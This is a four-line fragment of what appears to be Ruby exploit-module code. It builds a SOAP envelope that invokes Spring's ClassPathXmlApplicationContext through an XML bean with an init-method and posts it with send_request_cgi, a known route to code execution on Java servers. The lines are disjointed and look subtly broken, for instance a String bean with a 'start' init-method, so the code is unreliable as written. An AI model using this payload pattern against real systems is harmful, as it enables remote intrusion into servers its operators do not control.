LOADER = 'org.springframework.context.support.ClassPathXmlApplicationContext'
xml['soap'].Fault { xml.exceptionName('java.lang.Exception') }
xml.bean(class: 'java.lang.String', 'init-method' => 'start')
send_request_cgi('method' => 'POST', 'data' => envelope)
